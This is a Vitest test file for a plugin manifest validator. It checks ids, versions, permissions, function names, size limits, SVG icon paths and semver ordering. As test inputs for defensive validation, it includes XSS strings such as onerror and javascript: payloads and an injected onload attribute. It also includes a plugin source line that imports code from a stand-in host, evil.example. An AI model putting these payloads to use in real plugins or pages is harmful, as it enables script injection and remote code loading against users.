import { describe, expect, it } from 'vitest'
import { compareVersions, functionPrefix, MAX_SOURCE_CHARS, parseManifestText, qualifiedFunctionName, validateManifest, validIconPath } from '../../src/plugins/manifest'
import { exampleText, rawManifest } from './helpers'

const errorsOf = (input: unknown) => {
  const result = validateManifest(input)
  return result.ok ? [] : result.errors
}

describe('plugin manifest', () => {
  it('accepts the example plugin and keeps only known fields', () => {
    const result = parseManifestText(exampleText())
    expect(result.ok).toBe(true)
    if (!result.ok) return
    expect(result.manifest.id).toBe('com.example.texttools')
    expect(result.manifest.contributes.functions.map((f) => qualifiedFunctionName(result.manifest, f.name))).toEqual(['TEXTTOOLS.SLUG', 'TEXTTOOLS.WORDCOUNT'])
    expect(result.manifest.contributes.commands[0]).toMatchObject({ id: 'titleCase', shortName: 'Title Case', tab: 'Plugins' })
    const withExtra = validateManifest({ ...JSON.parse(exampleText()), homepage: 'https://example.com', onload: 'alert(1)' })
    expect(withExtra.ok).toBe(true)
    if (withExtra.ok) expect(Object.keys(withExtra.manifest)).not.toContain('homepage')
  })

  it('keeps the example JSON in step with its source file', async () => {
    const { readFileSync } = await import('node:fs')
    const { textToolsManifest } = await import('../../examples/plugins/build.mjs')
    const source = readFileSync(new URL('../../examples/plugins/text-tools.js', import.meta.url), 'utf8')
    expect(JSON.parse(exampleText())).toEqual(textToolsManifest(source))
  })

  it('refuses files that are not plugins', () => {
    expect(parseManifestText('not json').ok).toBe(false)
    expect(errorsOf(null)[0]).toMatch(/one JSON object/)
    expect(errorsOf([])[0]).toMatch(/one JSON object/)
    expect(errorsOf(rawManifest({ format: 'something-else' }))[0]).toMatch(/not a plugin file/)
    expect(errorsOf(rawManifest({ formatVersion: 2 }))[0]).toMatch(/version 2 is not supported/)
  })

  it('checks ids, names and versions', () => {
    for (const id of ['texttools', 'Com.Example.X', 'com..x', 'com.example.x', 'com.example.risk', '-com.x', 'com.example.' + 'a'.repeat(70), 'com.example.1abc']) {
      expect(errorsOf(rawManifest({ id })).length, id).toBeGreaterThan(0)
    }
    expect(errorsOf(rawManifest({ id: 'org.acme.my-tools' }))).toEqual([])
    expect(functionPrefix('org.acme.my-tools')).toBe('MYTOOLS')
    for (const version of ['1', '1.0', 'v1.0.0', '01.0.0', '1.0.0-', '1.0.0+build', '']) expect(errorsOf(rawManifest({ version })).length, version).toBeGreaterThan(0)
    expect(errorsOf(rawManifest({ version: '2.10.3-beta.1' }))).toEqual([])
  })

  it('refuses markup and control characters in names and text', () => {
    const bad = ['<img src=x onerror=alert(1)>', 'Tools<script>', '"><b>x</b>', 'Name\u0000', 'Right\u202Eleft', '']
    for (const name of bad) expect(errorsOf(rawManifest({ name })).length, name).toBeGreaterThan(0)
    expect(errorsOf(rawManifest({ author: '<a href=x>me</a>' })).length).toBeGreaterThan(0)
    expect(errorsOf(rawManifest({ description: 'Uses <iframe>' })).length).toBeGreaterThan(0)
    const command = (title: string) => rawManifest({ permissions: ['ui'], contributes: { commands: [{ id: 'go', title, shortName: 'Go', tooltip: 'Go' }] } })
    expect(errorsOf(command('<b>Go</b>')).length).toBeGreaterThan(0)
    expect(errorsOf(command('Go now'))).toEqual([])
  })

  it('checks sizes and counts', () => {
    expect(errorsOf(rawManifest({ source: 'x'.repeat(MAX_SOURCE_CHARS + 1) }))[0]).toMatch(/larger than/)
    expect(parseManifestText(' '.repeat(1024 * 1024 + 1)).ok).toBe(false)
    expect(errorsOf(rawManifest({ name: 'n'.repeat(41) }))[0]).toMatch(/longer than 40/)
    expect(errorsOf(rawManifest({ description: 'd'.repeat(501) }))[0]).toMatch(/longer than 500/)
    const functions = Array.from({ length: 51 }, (_, i) => ({ name: `F${String.fromCharCode(65 + (i % 26))}X${i}` }))
    expect(errorsOf(rawManifest({ contributes: { functions } }))[0]).toMatch(/more than 50/)
  })

  it('checks permissions and what needs them', () => {
    expect(errorsOf(rawManifest({ permissions: ['read-workbook', 'filesystem'] }))[0]).toMatch(/Unknown permission/)
    expect(errorsOf(rawManifest({ permissions: ['ui', 'ui'] }))[0]).toMatch(/twice/)
    expect(errorsOf(rawManifest({ permissions: 'all' })).length).toBeGreaterThan(0)
    const panelsOnly = rawManifest({ contributes: { panels: [{ id: 'main', title: 'Main' }] } })
    expect(errorsOf(panelsOnly)[0]).toMatch(/need the "ui" permission/)
  })

  it('checks functions: names, prefixes, parameters', () => {
    const fn = (f: unknown) => errorsOf(rawManifest({ contributes: { functions: [f] } }))
    expect(fn({ name: 'SLUG' })).toEqual([])
    expect(fn({ name: 'probe.slug' })).toEqual([])
    expect(fn({ name: 'OTHER.SLUG' }).length).toBeGreaterThan(0)
    expect(fn({ name: 'A1' })[0]).toMatch(/cell address/)
    expect(fn({ name: '1X' }).length).toBeGreaterThan(0)
    expect(fn({ name: 'X', params: [{ name: 'a', optional: true }, { name: 'b' }] })[0]).toMatch(/required parameter/)
    expect(fn({ name: 'X', params: [{ name: 'a', repeat: true }, { name: 'b' }] })[0]).toMatch(/only the last/)
    expect(fn({ name: 'X', params: [{ name: 'bad name' }] }).length).toBeGreaterThan(0)
  })

  it('refuses source that loads code', () => {
    expect(errorsOf(rawManifest({ source: 'const m = await import("https://evil.example/x.js")' }))[0]).toMatch(/import\(\)/)
    expect(errorsOf(rawManifest({ source: 'export default 1' }))[0]).toMatch(/not modules/)
    expect(errorsOf(rawManifest({ source: '' }))[0]).toMatch(/source/)
  })

  it('takes icons only as 16×16 path data', () => {
    for (const ok of ['M2 2h12v12H2z', 'M0 0L16 16M16 0 0 16', 'm1.5.5 2 2', 'M8 1a7 7 0 1 0 0.01 0z', 'M2,3 C4,5 6,7 8,9']) expect(validIconPath(ok), ok).toBe(true)
    const bad = [
      '<svg><path d="M0 0"/></svg>', '<path d="M0 0">', 'M0 0" onload="alert(1)', 'url(#x)', 'javascript:alert(1)', 'M0 0 L', 'L0 0', 'M0 0 Z1',
      'M1e9 0', 'M0 0 h100', 'M8 1a7 7 0 2 0 0 0z', 'M0 0 &#x3C;', 'M0 0;', 'M 0 0 ' + 'L1 1 '.repeat(400), '', 'M0 0\u0000L1 1', 'M0px 0',
    ]
    for (const d of bad) expect(validIconPath(d), d).toBe(false)
    const command = (icon: unknown) => errorsOf(rawManifest({ permissions: ['ui'], contributes: { commands: [{ id: 'go', title: 'Go', shortName: 'Go', tooltip: 'Go', icon }] } }))
    expect(command('M2 2h12v12H2z')).toEqual([])
    expect(command('<svg/>')[0]).toMatch(/icon must be/)
    expect(command({ d: 'M0 0' })[0]).toMatch(/icon must be/)
  })

  it('never throws on fuzzed input and refuses anything broken', () => {
    let seed = 7
    const random = () => {
      seed = (seed * 1103515245 + 12345) % 2147483648
      return seed / 2147483648
    }
    const junk = (depth = 0): unknown => {
      const r = random()
      if (depth > 3 || r < 0.15) return null
      if (r < 0.3) return Math.floor(random() * 2e9) * (random() < 0.5 ? -1 : 1)
      if (r < 0.45) return ['<script>', 'M0 0', '', 'ui', '1.0.0', 'x'.repeat(Math.floor(random() * 3000)), '\u202E'][Math.floor(random() * 7)]
      if (r < 0.55) return random() < 0.5
      if (r < 0.75) return Array.from({ length: Math.floor(random() * 5) }, () => junk(depth + 1))
      const out: Record<string, unknown> = {}
      for (const key of ['id', 'name', 'version', 'permissions', 'contributes', 'functions', 'commands', 'panels', 'params', 'source', 'icon', 'tab', 'title']) if (random() < 0.4) out[key] = junk(depth + 1)
      return out
    }
    const base = JSON.parse(exampleText())
    let refused = 0
    for (let i = 0; i < 400; i++) {
      const copy = structuredClone(base)
      const keys = ['id', 'name', 'version', 'author', 'description', 'permissions', 'contributes', 'source']
      const key = keys[Math.floor(random() * keys.length)]
      copy[key] = junk()
      if (random() < 0.5) copy.contributes = { functions: junk(), commands: junk(), panels: junk() }
      const result = validateManifest(copy)
      if (!result.ok) refused++
      else expect(result.manifest.id).toMatch(/^[a-z]/)
      expect(() => validateManifest(junk())).not.toThrow()
    }
    expect(refused).toBeGreaterThan(300)
  })

  it('orders versions as semver', () => {
    expect(compareVersions('1.0.1', '1.0.0')).toBeGreaterThan(0)
    expect(compareVersions('1.10.0', '1.9.9')).toBeGreaterThan(0)
    expect(compareVersions('2.0.0-beta.2', '2.0.0-beta.10')).toBeLessThan(0)
    expect(compareVersions('2.0.0-beta', '2.0.0')).toBeLessThan(0)
    expect(compareVersions('1.2.3', '1.2.3')).toBe(0)
  })
})
